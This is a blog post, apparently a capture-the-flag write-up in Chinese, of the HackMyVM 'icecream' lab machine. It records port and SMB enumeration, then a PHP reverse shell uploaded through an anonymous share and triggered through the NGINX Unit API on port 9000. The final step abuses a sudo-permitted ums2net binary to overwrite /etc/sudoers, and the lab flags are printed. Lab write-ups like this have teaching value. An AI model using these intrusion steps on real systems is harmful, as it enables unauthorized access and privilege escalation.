---
date: 2025-02-17T20:18:02+08:00
title : 'HackMyVM-icecream'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.22 -p 22,80,139,445,9000 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-17 07:17 EST
Nmap scan report for 192.168.1.22
Host is up (0.00090s latency).

PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)
| ssh-hostkey:
|   256 68:94:ca:2f:f7:62:45:56:a4:67:84:59:1b:fe:e9:bc (ECDSA)
|_  256 3b:79:1a:21:81:af:75:c2:c1:2e:4e:f5:a3:9c:c9:e3 (ED25519)
80/tcp   open  http        nginx 1.22.1
|_http-title: 403 Forbidden
|_http-server-header: nginx/1.22.1
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
9000/tcp open  cslistener?
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.1 404 Not Found
|     Server: Unit/1.33.0
|     Date: Mon, 17 Feb 2025 12:17:23 GMT
|     Content-Type: application/json
|     Content-Length: 40
|     Connection: close
|     "error": "Value doesn't exist."
|   GetRequest:
|     HTTP/1.1 200 OK
|     Server: Unit/1.33.0
|     Date: Mon, 17 Feb 2025 12:17:23 GMT
|     Content-Type: application/json
|     Content-Length: 1042
|     Connection: close
|     "certificates": {},
|     "js_modules": {},
|     "config": {
|     "listeners": {},
|     "routes": [],
|     "applications": {}
|     "status": {
|     "modules": {
|     "python": {
|     "version": "3.11.2",
|     "lib": "/usr/lib/unit/modules/python3.11.unit.so"
|     "php": {
|     "version": "8.2.18",
|     "lib": "/usr/lib/unit/modules/php.unit.so"
|     "perl": {
|     "version": "5.36.0",
|     "lib": "/usr/lib/unit/modules/perl.unit.so"
|     "ruby": {
|     "version": "3.1.2",
|     "lib": "/usr/lib/unit/modules/ruby.unit.so"
|     "java": {
|     "version": "17.0.11",
|     "lib": "/usr/lib/unit/modules/java17.unit.so"
|     "wasm": {
|     "version": "0.1",
|     "lib": "/usr/lib/unit/modules/wasm.unit.so"
|   HTTPOptions:
|     HTTP/1.1 405 Method Not Allowed
|     Server: Unit/1.33.0
|     Date: Mon, 17 Feb 2025 12:17:23 GMT
|     Content-Type: application/json
|     Content-Length: 35
|     Connection: close
|_    "error": "Invalid method."
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port9000-TCP:V=7.95%I=7%D=2/17%Time=67B328D3%P=x86_64-pc-linux-gnu%r(Ge
SF:tRequest,4A8,"HTTP/1\.1\x20200\x20OK\r\nServer:\x20Unit/1\.33\.0\r\nDat
SF:e:\x20Mon,\x2017\x20Feb\x202025\x2012:17:23\x20GMT\r\nContent-Type:\x20
SF:application/json\r\nContent-Length:\x201042\r\nConnection:\x20close\r\n
SF:\r\n{\r\n\t\"certificates\":\x20{},\r\n\t\"js_modules\":\x20{},\r\n\t\"
SF:config\":\x20{\r\n\t\t\"listeners\":\x20{},\r\n\t\t\"routes\":\x20\[\],
SF:\r\n\t\t\"applications\":\x20{}\r\n\t},\r\n\r\n\t\"status\":\x20{\r\n\t
SF:\t\"modules\":\x20{\r\n\t\t\t\"python\":\x20{\r\n\t\t\t\t\"version\":\x
SF:20\"3\.11\.2\",\r\n\t\t\t\t\"lib\":\x20\"/usr/lib/unit/modules/python3\
SF:.11\.unit\.so\"\r\n\t\t\t},\r\n\r\n\t\t\t\"php\":\x20{\r\n\t\t\t\t\"ver
SF:sion\":\x20\"8\.2\.18\",\r\n\t\t\t\t\"lib\":\x20\"/usr/lib/unit/modules
SF:/php\.unit\.so\"\r\n\t\t\t},\r\n\r\n\t\t\t\"perl\":\x20{\r\n\t\t\t\t\"v
SF:ersion\":\x20\"5\.36\.0\",\r\n\t\t\t\t\"lib\":\x20\"/usr/lib/unit/modul
SF:es/perl\.unit\.so\"\r\n\t\t\t},\r\n\r\n\t\t\t\"ruby\":\x20{\r\n\t\t\t\t
SF:\"version\":\x20\"3\.1\.2\",\r\n\t\t\t\t\"lib\":\x20\"/usr/lib/unit/mod
SF:ules/ruby\.unit\.so\"\r\n\t\t\t},\r\n\r\n\t\t\t\"java\":\x20{\r\n\t\t\t
SF:\t\"version\":\x20\"17\.0\.11\",\r\n\t\t\t\t\"lib\":\x20\"/usr/lib/unit
SF:/modules/java17\.unit\.so\"\r\n\t\t\t},\r\n\r\n\t\t\t\"wasm\":\x20{\r\n
SF:\t\t\t\t\"version\":\x20\"0\.1\",\r\n\t\t\t\t\"lib\":\x20\"/usr/lib/uni
SF:t/modules/wasm\.unit\.so\"\r\n\t\t\t},\r\n\r\n\t\t")%r(HTTPOptions,C7,"
SF:HTTP/1\.1\x20405\x20Method\x20Not\x20Allowed\r\nServer:\x20Unit/1\.33\.
SF:0\r\nDate:\x20Mon,\x2017\x20Feb\x202025\x2012:17:23\x20GMT\r\nContent-T
SF:ype:\x20application/json\r\nContent-Length:\x2035\r\nConnection:\x20clo
SF:se\r\n\r\n{\r\n\t\"error\":\x20\"Invalid\x20method\.\"\r\n}\r\n")%r(Fou
SF:rOhFourRequest,C3,"HTTP/1\.1\x20404\x20Not\x20Found\r\nServer:\x20Unit/
SF:1\.33\.0\r\nDate:\x20Mon,\x2017\x20Feb\x202025\x2012:17:23\x20GMT\r\nCo
SF:ntent-Type:\x20application/json\r\nContent-Length:\x2040\r\nConnection:
SF:\x20close\r\n\r\n{\r\n\t\"error\":\x20\"Value\x20doesn't\x20exist\.\"\r
SF:\n}\r\n");
MAC Address: 08:00:27:D2:7B:D8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb2-time:
|   date: 2025-02-17T12:17:24
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: ICECREAM, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)

$ ping6 -I eth0 -c 3 ff02::1
ping6: Warning: IPv6 link-local address on ICMP datagram socket may require ifname or scope-id => use: address%<ifname|scope-id>
ping6: Warning: source address might be selected on device other than: eth0
PING ff02::1 (ff02::1) from :: eth0: 56 data bytes
64 bytes from fe80::20c:29ff:fe09:4b2d%eth0: icmp_seq=1 ttl=64 time=0.035 ms
64 bytes from fe80::a00:27ff:fed2:7bd8%eth0: icmp_seq=1 ttl=64 time=1.05 ms
64 bytes from fe80::1%eth0: icmp_seq=1 ttl=64 time=28.6 ms
64 bytes from fe80::20c:29ff:fe09:4b2d%eth0: icmp_seq=2 ttl=64 time=0.040 ms
64 bytes from fe80::a00:27ff:fed2:7bd8%eth0: icmp_seq=2 ttl=64 time=1.10 ms
64 bytes from fe80::1%eth0: icmp_seq=2 ttl=64 time=2.20 ms
64 bytes from fe80::20c:29ff:fe09:4b2d%eth0: icmp_seq=3 ttl=64 time=0.067 ms

--- ff02::1 ping statistics ---
3 packets transmitted, 3 received, +4 duplicates, 0% packet loss, time 2004ms
rtt min/avg/max/mdev = 0.035/4.727/28.602/9.774 ms

$ nmap -6 -p- fe80::a00:27ff:fed2:7bd8%eth0 -o nmapscan/ports_ipv6
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
MAC Address: 08:00:27:D2:7B:D8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ enum4linux 192.168.1.22
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Mon Feb 17 07:22:12 2025

 =========================================( Target Information )=========================================

Target ........... 192.168.1.22
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none


 ============================( Enumerating Workgroup/Domain on 192.168.1.22 )============================


[+] Got domain/workgroup name: WORKGROUP


 ================================( Nbtstat Information for 192.168.1.22 )================================

Looking up status of 192.168.1.22
        ICECREAM        <00> -         B <ACTIVE>  Workstation Service
        ICECREAM        <03> -         B <ACTIVE>  Messenger Service
        ICECREAM        <20> -         B <ACTIVE>  File Server Service
        ..__MSBROWSE__. <01> - <GROUP> B <ACTIVE>  Master Browser
        WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
        WORKGROUP       <1d> -         B <ACTIVE>  Master Browser
        WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

        MAC Address = 00-00-00-00-00-00

 ===================================( Session Check on 192.168.1.22 )===================================


[+] Server 192.168.1.22 allows sessions using username '', password ''


 ================================( Getting domain SID for 192.168.1.22 )================================

Domain Name: WORKGROUP
Domain Sid: (NULL SID)

[+] Can't determine if host is part of domain or part of a workgroup


 ===================================( OS information on 192.168.1.22 )===================================


[E] Can't get OS info with smbclient


[+] Got OS info for 192.168.1.22 from srvinfo:
        ICECREAM       Wk Sv PrQ Unx NT SNT Samba 4.17.12-Debian
        platform_id     :       500
        os version      :       6.1
        server type     :       0x809a03


 =======================================( Users on 192.168.1.22 )=======================================

Use of uninitialized value $users in print at ./enum4linux.pl line 972.
Use of uninitialized value $users in pattern match (m//) at ./enum4linux.pl line 975.

Use of uninitialized value $users in print at ./enum4linux.pl line 986.
Use of uninitialized value $users in pattern match (m//) at ./enum4linux.pl line 988.

 =================================( Share Enumeration on 192.168.1.22 )=================================

smbXcli_negprot_smb1_done: No compatible protocol selected by server.

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        icecream        Disk      tmp Folder
        IPC$            IPC       IPC Service (Samba 4.17.12-Debian)
        nobody          Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.
Protocol negotiation to server 192.168.1.22 (for a protocol between LANMAN1 and NT1) failed: NT_STATUS_INVALID_NETWORK_RESPONSE
Unable to connect with SMB1 -- no workgroup available

[+] Attempting to map shares on 192.168.1.22

//192.168.1.22/print$   Mapping: DENIED Listing: N/A Writing: N/A
//192.168.1.22/icecream Mapping: OK Listing: OK Writing: N/A

[E] Can't understand response:

NT_STATUS_CONNECTION_REFUSED listing \*
//192.168.1.22/IPC$     Mapping: N/A Listing: N/A Writing: N/A
//192.168.1.22/nobody   Mapping: DENIED Listing: N/A Writing: N/A

 ============================( Password Policy Information for 192.168.1.22 )============================



[+] Attaching to 192.168.1.22 using a NULL share

[+] Trying protocol 139/SMB...

[+] Found domain(s):

        [+] ICECREAM
        [+] Builtin

[+] Password Info for Domain: ICECREAM

        [+] Minimum password length: 5
        [+] Password history length: None
        [+] Maximum password age: 37 days 6 hours 21 minutes
        [+] Password Complexity Flags: 000000

                [+] Domain Refuse Password Change: 0
                [+] Domain Password Store Cleartext: 0
                [+] Domain Password Lockout Admins: 0
                [+] Domain Password No Clear Change: 0
                [+] Domain Password No Anon Change: 0
                [+] Domain Password Complex: 0

        [+] Minimum password age: None
        [+] Reset Account Lockout Counter: 30 minutes
        [+] Locked Account Duration: 30 minutes
        [+] Account Lockout Threshold: None
        [+] Forced Log off Time: 37 days 6 hours 21 minutes



[+] Retieved partial password policy with rpcclient:


Password Complexity: Disabled
Minimum Password Length: 5


 =======================================( Groups on 192.168.1.22 )=======================================


[+] Getting builtin groups:


[+]  Getting builtin group memberships:


[+]  Getting local groups:


[+]  Getting local group memberships:


[+]  Getting domain groups:


[+]  Getting domain group memberships:


 ==================( Users on 192.168.1.22 via RID cycling (RIDS: 500-550,1000-1050) )==================


[I] Found new SID:
S-1-22-1

[I] Found new SID:
S-1-5-32

[I] Found new SID:
S-1-5-32

[I] Found new SID:
S-1-5-32

[I] Found new SID:
S-1-5-32

[+] Enumerating users using SID S-1-5-32 and logon username '', password ''

S-1-5-32-544 BUILTIN\Administrators (Local Group)
S-1-5-32-545 BUILTIN\Users (Local Group)
S-1-5-32-546 BUILTIN\Guests (Local Group)
S-1-5-32-547 BUILTIN\Power Users (Local Group)
S-1-5-32-548 BUILTIN\Account Operators (Local Group)
S-1-5-32-549 BUILTIN\Server Operators (Local Group)
S-1-5-32-550 BUILTIN\Print Operators (Local Group)

[+] Enumerating users using SID S-1-5-21-780586060-1811573838-1416508090 and logon username '', password ''

S-1-5-21-780586060-1811573838-1416508090-501 ICECREAM\nobody (Local User)
S-1-5-21-780586060-1811573838-1416508090-513 ICECREAM\None (Domain Group)

[+] Enumerating users using SID S-1-22-1 and logon username '', password ''

S-1-22-1-1000 Unix User\ice (Local User)

 ===============================( Getting printer info for 192.168.1.22 )===============================

No printers returned.


enum4linux complete on Mon Feb 17 07:22:34 2025

$ smbclient //192.168.1.93/icecream
Password for [WORKGROUP\dingtom]:
smb: \> ls
  .                                   D        0  Mon Feb 17 07:23:16 2025
  ..                                  D        0  Sun Oct  6 06:06:38 2024
  systemd-private-97d1a26222cf43869bf29bf174e10503-systemd-timesyncd.service-LWuh3M      D        0  Mon Feb 17 07:13:16 2025
  .font-unix                         DH        0  Mon Feb 17 07:13:15 2025
  .XIM-unix                          DH        0  Mon Feb 17 07:13:15 2025
  .ICE-unix                          DH        0  Mon Feb 17 07:13:15 2025
  .X11-unix                          DH        0  Mon Feb 17 07:13:15 2025
  systemd-private-97d1a26222cf43869bf29bf174e10503-systemd-logind.service-Di0p14      D        0  Mon Feb 17 07:13:16 2025

                19480400 blocks of size 1024. 16155884 blocks available
```

就是 tmp 目录

```text
smb: \> put 2.php
putting file re.php as \2.php (1479.3 kb/s) (average 1479.3 kb/s)

$ curl 'http://192.168.1.93/2.php'
$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.22] 57818
SOCKET: Shell has connected! PID: 1015
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

这段 JSON 数据看起来是来自 NGINX Unit 的状态页面输出。NGINX Unit 是 NGINX 提供的一种应用程序服务器，旨在支持多种编程语言（如 Python、PHP、Perl、Ruby、Java 等），并允许开发人员直接在其上托管和运行应用程序。该数据表示了当前运行状态和配置。

```text
$ curl 'http://192.168.1.22:9000/'
{
        "certificates": {},
        "js_modules": {},
        "config": {
                "listeners": {},
                "routes": [],
                "applications": {}
        },

        "status": {
                "modules": {
                        "python": {
                                "version": "3.11.2",
                                "lib": "/usr/lib/unit/modules/python3.11.unit.so"
                        },

                        "php": {
                                "version": "8.2.18",
                                "lib": "/usr/lib/unit/modules/php.unit.so"
                        },

                        "perl": {
                                "version": "5.36.0",
                                "lib": "/usr/lib/unit/modules/perl.unit.so"
                        },

                        "ruby": {
                                "version": "3.1.2",
                                "lib": "/usr/lib/unit/modules/ruby.unit.so"
                        },

                        "java": {
                                "version": "17.0.11",
                                "lib": "/usr/lib/unit/modules/java17.unit.so"
                        },

                        "wasm": {
                                "version": "0.1",
                                "lib": "/usr/lib/unit/modules/wasm.unit.so"
                        },

                        "wasm-wasi-component": {
                                "version": "0.1",
                                "lib": "/usr/lib/unit/modules/wasm_wasi_component.unit.so"
                        }
                },

                "connections": {
                        "accepted": 0,
                        "active": 0,
                        "idle": 0,
                        "closed": 0
                },

                "requests": {
                        "total": 0
                },

                "applications": {}
        }
}
```

发现可以 PUT

```text
https://unit.nginx.org/configuration/#applications

$ curl 'http://192.168.1.93:9000/config'
{
        "listeners": {
                "*:8888": {
                        "pass": "routes"
                }
        },

        "routes": [],
        "applications": {}
}

$ curl 'http://192.168.1.93:9000/config' -X PUT
{
        "error": "Invalid JSON.",
        "detail": "An empty JSON payload isn't allowed.  It must be either a literal (null, true, or false), a number, a string (in double quotes \"\"), an array (with brackets []), or an object (with braces {}).",
        "location": {
                "offset": 0,
                "line": 1,
                "column": 1
        }
}



$ curl 'http://192.168.1.93:8888/2.php'
<pre>DAEMONIZE: Child process forked off successfully, parent process will now exit...
</pre>

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.93] 34542
SOCKET: Shell has connected! PID: 714
id
uid=1000(ice) gid=1000(ice) grupos=1000(ice),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev),110(bluetooth)

ice@icecream:/home/ice$ cat user.txt
HMVaneraseroflove

ice@icecream:/$ sudo -l
Matching Defaults entries for ice on icecream:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User ice may run the following commands on icecream:
    (ALL) NOPASSWD: /usr/sbin/ums2net


ice@icecream:~$ sudo /usr/sbin/ums2net -c config -d
ums2net[813]: Totally write 28 bytes to /etc/sudoers


root@icecream:~# id
uid=0(root) gid=0(root) grupos=0(root)

ice@icecream:~$ sudo -l
/etc/sudoers:2:11: error de sintaxis
 with the 'visudo' command as root.
          ^~~~~~~~
Matching Defaults entries for ice on icecream:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User ice may run the following commands on icecream:
    (ALL) NOPASSWD: ALL
    (ALL) NOPASSWD: /usr/sbin/ums2net

ice@icecream:~$ sudo su
root@icecream:~# cat root.txt
HMViminvisible
```
